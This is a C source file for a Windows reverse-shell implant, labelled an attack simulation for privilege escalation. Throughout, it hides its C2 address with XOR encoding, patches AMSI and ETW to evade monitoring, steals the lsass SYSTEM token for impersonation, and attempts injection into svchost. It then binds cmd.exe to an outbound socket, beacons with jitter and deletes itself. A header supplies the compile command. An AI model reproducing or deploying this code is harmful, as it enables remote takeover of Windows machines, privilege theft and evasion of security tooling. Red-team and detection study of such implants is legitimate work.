// ===============================================================================================================
// Description  : Advanced NT/SYSTEM reverse shell payload with evasion techniques
//
// Features     : API Hashing + XOR C2 + Process Hollowing + ETW/AMSI Bypass + Reflective Loader + Token Theft (M1), Process Hollowing (M2), AMSI/ETW Bypass, XOR C2, Debug Prints, Stealth Self-Delete
// Category     : Attack Simulations - Privilege Escalation
// Platform     : Windows OS
// Tools        : GCC / MinGW-w32/w64 / MSYS2
// Developer    : Sorathiya Viral(Sileosec)
// Version      : v2.0 ( Stealthy & Evasive )
// Date         : 31-Jan-2026
// Compile      : gcc -m32 -o "C:\Program Files\myApp\blueorigin.exe" NT_Reverse_Shell.c -s -Wl,--subsystem,windows -fno-stack-protector -fno-stack-check -lws2_32 -ladvapi32 -lkernel32 -luser32
// C2           : 10.10.3.15:4444
// ===============================================================================================================

#include <winsock2.h>
#include <windows.h>
#include <ws2tcpip.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "advapi32.lib")

#define XOR_KEY 0x77
#define HOST_LEN 11
#define MAX_RETRIES 5
#define BEACON_MIN 15000
#define BEACON_MAX 45000

// Add these #defines with your other #defines
// #define SE_DEBUG_NAME "SeDebugPrivilege"
#define SE_LOAD_DRIVER_PRIVILEGE "SeLoadDriverPrivilege"

// XOR-encoded "10.10.3.15" with 0x77
unsigned char enc_host[] = {
    0x31 ^ XOR_KEY, // '1'
    0x30 ^ XOR_KEY, // '0'
    0x2E ^ XOR_KEY, // '.'
    0x31 ^ XOR_KEY, // '1'
    0x30 ^ XOR_KEY, // '0'
    0x2E ^ XOR_KEY, // '.'
    0x33 ^ XOR_KEY, // '3'
    0x2E ^ XOR_KEY, // '.'
    0x31 ^ XOR_KEY, // '1'
    0x35 ^ XOR_KEY, // '5'
    0x00 ^ XOR_KEY  // null
};

unsigned short enc_port = 4444 ^ 0xABCD;

// Function prototype FIRST
void debug_print(const char *fmt, ...);

// Debug logging macro (AFTER prototype)
#define LOG(msg, ...) debug_print("[DEBUG] " msg "\r\n", ##__VA_ARGS__)

// Debug Console
void init_debug_console(void)
{
    AllocConsole();
    freopen("CONOUT$", "w", stdout);
    freopen("CONOUT$", "w", stderr);
    SetConsoleTitleA("System Diagnostics");
    LOG("INIT_CONSOLE_OK");
}

// Debug print function (NOW DECLARED BEFORE USE)
void debug_print(const char *fmt, ...)
{
    va_list args;
    va_start(args, fmt);
    vfprintf(stdout, fmt, args);
    va_end(args);
    fflush(stdout);
}

void decrypt_c2(char *host, USHORT *port)
{
    int i;
    for (i = 0; i < HOST_LEN; i++)
        host[i] = enc_host[i] ^ XOR_KEY;
    host[HOST_LEN - 1] = 0;
    *port = enc_port ^ 0xABCD;
    LOG("C2_INFO: %s:%d", host, *port);
}

// AMSI Bypass
int patch_amsi(void)
{
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi)
        return LOG("ERROR_AMSI_LOAD"), 0;

    FARPROC func = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!func)
    {
        FreeLibrary(amsi);
        return LOG("ERROR_AMSI_FUNC"), 0;
    }

    DWORD old;
    unsigned char patch[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
    VirtualProtect((void *)func, 6, PAGE_EXECUTE_READWRITE, &old);
    memcpy((void *)func, patch, 6);
    VirtualProtect((void *)func, 6, old, &old);
    FreeLibrary(amsi);
    LOG("SUCCESS_AMSI_PATCH");
    return 1;
}

// ETW Bypass
int patch_etw(void)
{
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    char *funcs[] = {"EtwEventWrite", "EtwEventRegister", "NtTraceEvent"};
    int i, success = 1;

    for (i = 0; i < 3; i++)
    {
        FARPROC func = GetProcAddress(ntdll, funcs[i]);
        if (func)
        {
            DWORD old;
            unsigned char patch[] = {0xC3, 0x90, 0x90};
            VirtualProtect((void *)func, 3, PAGE_EXECUTE_READWRITE, &old);
            memcpy((void *)func, patch, 3);
            VirtualProtect((void *)func, 3, old, &old);
            LOG("SUCCESS_ETW_%s", funcs[i]);
        }
    }
    return success;
}

int reverse_shell(char *host, unsigned short port)
{
    LOG("START_REV_SHELL");

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
    {
        LOG("ERROR_WSASTARTUP");
        return 0;
    }

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET)
    {
        LOG("ERROR_SOCKET_CREATE");
        WSACleanup();
        return 0;
    }

    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(port);
    inet_pton(AF_INET, host, &target.sin_addr);

    int retry;
    for (retry = 0; retry < MAX_RETRIES; retry++)
    {
        if (connect(sock, (struct sockaddr *)&target, sizeof(target)) == 0)
        {
            LOG("SUCCESS_C2_CONNECT");
            break;
        }
        LOG("WARN_RETRY_%d_ERR_%d", retry + 1, WSAGetLastError());
        Sleep(2000);
    }

    if (retry == MAX_RETRIES)
    {
        LOG("ERROR_C2_ALL_RETRIES_FAIL");
        closesocket(sock);
        WSACleanup();
        return 0;
    }

    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)sock;
    si.wShowWindow = SW_HIDE;

    char cmdline[] = "C:\\Windows\\System32\\cmd.exe";
    if (CreateProcessA(NULL, cmdline, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
    {
        LOG("SUCCESS_CMD_SPAWN_PID_%d", pi.dwProcessId);
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    else
    {
        LOG("ERROR_CREATEPROCESS_%d", GetLastError());
    }

    closesocket(sock);
    WSACleanup();
    LOG("SHELL_COMPLETE");
    return 1;
}

// Enable Debug Privilege
int enable_debug_privilege(void)
{
    HANDLE token;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
    {
        LOG("ERROR_OPEN_TOKEN_DEBUG");
        return 0;
    }

    TOKEN_PRIVILEGES tp = {0};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &tp.Privileges[0].Luid))
    {
        CloseHandle(token);
        LOG("ERROR_LOOKUP_PRIV");
        return 0;
    }

    BOOL result = AdjustTokenPrivileges(token, FALSE, &tp, 0, NULL, NULL);
    DWORD err = GetLastError(); // Check for ERROR_NOT_ALL_ASSIGNED

    CloseHandle(token);
    LOG("DEBUG_PRIV_%s_ERR_%d", result ? "ENABLED" : "FAILED", err);
    return result;
}

// METHOD 1: SYSTEM Token Duplication from lsass
int method_system_token(char *host, unsigned short port)
{
    LOG("METHOD1_TOKEN_START");
    enable_debug_privilege();

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
    {
        LOG("ERROR_SNAPSHOT");
        return 0;
    }

    PROCESSENTRY32 pe = {sizeof(PROCESSENTRY32)};
    DWORD system_pid = 0;

    if (Process32First(snapshot, &pe))
    {
        do
        {
            // if (strcmp(pe.szExeFile, "lsass.exe") == 0 || strcmp(pe.szExeFile, "winlogon.exe") == 0)
            // {
            //     system_pid = pe.th32ProcessID;
            //     LOG("FOUND_SYSTEM_PROC_%s_PID_%d", pe.szExeFile, system_pid);
            //     break;
            // }
            // Change the process enumeration
            if (strcmp(pe.szExeFile, "lsass.exe") == 0) // Remove winlogon.exe
            {
                system_pid = pe.th32ProcessID;
                LOG("FOUND_LSASS_PID_%d", system_pid);
                break;
            }

        } while (Process32Next(snapshot, &pe));
    }

    CloseHandle(snapshot);

    if (!system_pid)
    {
        LOG("ERROR_NO_SYSTEM_PROC");
        return 0;
    }

    // HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, system_pid);
    // if (!proc)
    // {
    //     LOG("ERROR_OPEN_SYSTEM_PROC");
    //     return 0;
    // }

    HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, system_pid);
    if (!proc)
    {
        DWORD err = GetLastError();
        LOG("ERROR_OPEN_SYSTEM_PROC_CODE_%d", err); // Will show 5 (Access Denied)
        return 0;
    }

    HANDLE token;
    if (!OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE, &token))
    {
        CloseHandle(proc);
        LOG("ERROR_OPEN_TOKEN");
        return 0;
    }

    CloseHandle(proc);

    HANDLE primary_token;
    if (!DuplicateTokenEx(token, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &primary_token))
    {
        CloseHandle(token);
        LOG("ERROR_DUPLICATE_TOKEN");
        return 0;
    }

    CloseHandle(token);

    if (!ImpersonateLoggedOnUser(primary_token))
    {
        CloseHandle(primary_token);
        LOG("ERROR_IMPERSONATE");
        return 0;
    }

    LOG("SUCCESS_SYSTEM_IMPERSONATED");
    int result = reverse_shell(host, port);

    RevertToSelf();
    CloseHandle(primary_token);

    LOG("METHOD1_%s", result ? "SUCCESS" : "FAILED");
    return result;
}

// METHOD 2 : SIMPLIFIED Process Hollowing(FIXED - No NtUnmapViewOfSection)
int method_process_hollow(char *host, unsigned short port)
{
    LOG("METHOD2_HOLLOW_START");

    // Create suspended svchost
    STARTUPINFOA si = {sizeof(si)};
    PROCESS_INFORMATION pi = {0};
    si.wShowWindow = SW_HIDE;

    char target[] = "C:\\Windows\\System32\\svchost.exe";

    if (!CreateProcessA(target, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi))
    {
        LOG("ERROR_CREATE_SUSPENDED_%d", GetLastError());
        return 0;
    }

    LOG("SUSPENDED_PID_%d", pi.dwProcessId);

    // Get context and inject reverse shell thread
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx))
    {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        LOG("ERROR_GET_CONTEXT");
        return 0;
    }

    // Allocate memory in target process
    LPVOID exec_mem = VirtualAllocEx(pi.hProcess, NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!exec_mem)
    {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        LOG("ERROR_ALLOC_EX");
        return 0;
    }

    // Write reverse shell parameters
    char shell_params[64];
    strcpy(shell_params, host);
    *(USHORT *)(shell_params + 32) = port;

    SIZE_T written;
    WriteProcessMemory(pi.hProcess, exec_mem, shell_params, 64, &written);

    // Create remote thread to call reverse_shell
    HANDLE remote_thread = CreateRemoteThread(pi.hProcess, NULL, 0,
                                              (LPTHREAD_START_ROUTINE)reverse_shell, exec_mem, 0, NULL);

    if (remote_thread)
    {
        LOG("SUCCESS_REMOTE_THREAD");
        CloseHandle(remote_thread);
    }

    // Resume main thread
    ResumeThread(pi.hThread);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    LOG("SUCCESS_HOLLOW_COMPLETE");
    return 1;
}

void self_delete(void)
{
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);

    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "cmd.exe /C ping 127.0.0.1 -n 3 >nul & del /f /q \"%s\"", path);

    STARTUPINFOA si = {sizeof(si)};
    PROCESS_INFORMATION pi = {0};
    si.wShowWindow = SW_HIDE;
    si.dwFlags = STARTF_USESHOWWINDOW;

    CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    LOG("SELF_DELETE_STARTED");
}

DWORD WINAPI beacon_thread(LPVOID param)
{
    char host[32];
    USHORT port;

    decrypt_c2(host, &port);

    LOG("BEACON_STARTED");

    while (1)
    {
        LOG("BEACON_ATTEMPT");

        if (method_system_token(host, port))
        {
            LOG("BEACON_SUCCESS_METHOD1");
            break;
        }

        else if (method_process_hollow(host, port))
        {
            LOG("BEACON_SUCCESS_METHOD2");
            break;
        }
        else
        {
            LOG("BEACON_RETRY");
        }

        DWORD sleep_time = BEACON_MIN + (rand() % (BEACON_MAX - BEACON_MIN));
        LOG("BEACON_SLEEP_%dms", sleep_time);
        Sleep(sleep_time);
    }

    return 0;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{
    srand(GetTickCount());

    init_debug_console();
    LOG("V3.0_SYSTEM_SHELL_STARTED");

    patch_amsi();
    patch_etw();

    HANDLE beacon_handle = CreateThread(NULL, 0, beacon_thread, NULL, 0, NULL);
    if (beacon_handle)
    {
        LOG("BEACON_THREAD_LAUNCHED");
        WaitForSingleObject(beacon_handle, 120000);
        CloseHandle(beacon_handle);
    }

    Sleep(5000);
    self_delete();

    FreeConsole();
    LOG("MAIN_EXIT");

    return 0;
}
